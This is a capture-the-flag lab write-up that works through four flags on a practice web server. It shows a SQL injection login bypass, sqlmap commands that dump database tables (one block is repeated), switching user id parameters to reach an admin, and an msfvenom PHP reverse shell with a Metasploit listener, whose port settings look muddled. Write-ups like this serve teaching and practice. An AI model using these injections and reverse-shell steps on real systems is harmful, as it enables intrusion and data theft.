**Situation -** An IP address is provided from which 4 flags can be found

**Goal -** Use SQL injection, php injection, cookie manipulation, and a reverse shell to get the flags

**Solution -** 

**Flag 1:**

The first flag is found simply by navigating to the site and viewing the 'robots.txt' file.  This file will display rules for web crawlers and can give important information.

**Flag 2:**

The second flag is found by sql injection.  In the username and password field we can type: '='

This will log us in as a user, with the url: 172.30.74.115/gigantic/profile.php?id=1

Aside from sending basic sql injection like the one we found by chance, we can use sql map to inject sql into forms and php url queries with the following commands.

php query sql injection:
 
sqlmap -u 172.30.74.115/gigantic/login.php?id=1

form sql query:

sqlmap -u 172.30.74.115/gigantic/login.php --forms --batch

Options:
burpsuite proxy (view http headers):   --proxy 'http://127.0.0.1'

Crawling method, which allows the ability to add cookie.  Did not prove to be especially effective without id specified.
sqlmap -u "http://172.30.70.98" --crawl=10 --level=3 --risk=2 --batch --forms --cookie=PHPSESSID=lff99ul72l7qpcnlnb8aj1bj86

Find databases
sqlmap -u "http://172.30.70.98/messageboard.php?id=1" --dbs

Find all tables within the databases map
sqlmap -u "http://172.30.68.73/messageboard.php?id=1" --tables -D information_schema 

Find tables for specified database
sqlmap -u "http://172.30.68.73/messageboard.php?id=1" --tables -D challenge

Find all columns of tables within database
sqlmap -u "http://172.30.68.73/messageboard.php?id=1" --columns -D challenge --dump

Return records of specific table
sqlmap -u "http://172.30.68.73/messageboard.php?id=1" --columns -T users --dump

Or do it the manual way by typing in the URL:
http://172.30.68.73/messageboard.php?id=1%20UNION%20SELECT%201,%20password%20,2,%203%20FROM%20users

Crawling method, which allows the ability to add cookie.  Did not prove to be especially effective without id specified.
sqlmap -u "http://172.30.70.98" --crawl=10 --level=3 --risk=2 --batch --forms --cookie=PHPSESSID=lff99ul72l7qpcnlnb8aj1bj86

Find databases
sqlmap -u "http://172.30.70.98/messageboard.php?id=1" --dbs

Find all tables within the databases map
sqlmap -u "http://172.30.68.73/messageboard.php?id=1" --tables -D information_schema 

Find tables for specified database
sqlmap -u "http://172.30.68.73/messageboard.php?id=1" --tables -D challenge

Find all columns of tables within database
sqlmap -u "http://172.30.68.73/messageboard.php?id=1" --columns -D challenge --dump

Return records of specific table
sqlmap -u "http://172.30.68.73/messageboard.php?id=1" --columns -T users --dump


**Flag 3 - **
Now that we know there is SQL injection in the login page.  In the url we can see the website passes a php query parameter id.  By changing the ID in the parameter, we can change users and switch until we find an admin.  Once we find an admin we can login with the username and the previous sql injection.

172.30.74.115/gigantic/profile.php?id=32

**Flag 4 -**
For the last flag, we need to upload a php file that can connect back to our machine.  I used msfvenom to create a shell and upload the file via the upload.php page.  Run the file with the URL:

172.30.74.115/gigantic/profile.php?id=1

msfvenom instructions

msfvenom -p php/reverse_php LHOST={local ip} LPORT = 4444 -f raw > phpshell.php

msfconsole
use exploit/multi/handler
set LPORT {local ip}
set RPORT 4444
run




sqlmap resource - https://resources.infosecinstitute.com/topic/important-sqlmap-commands/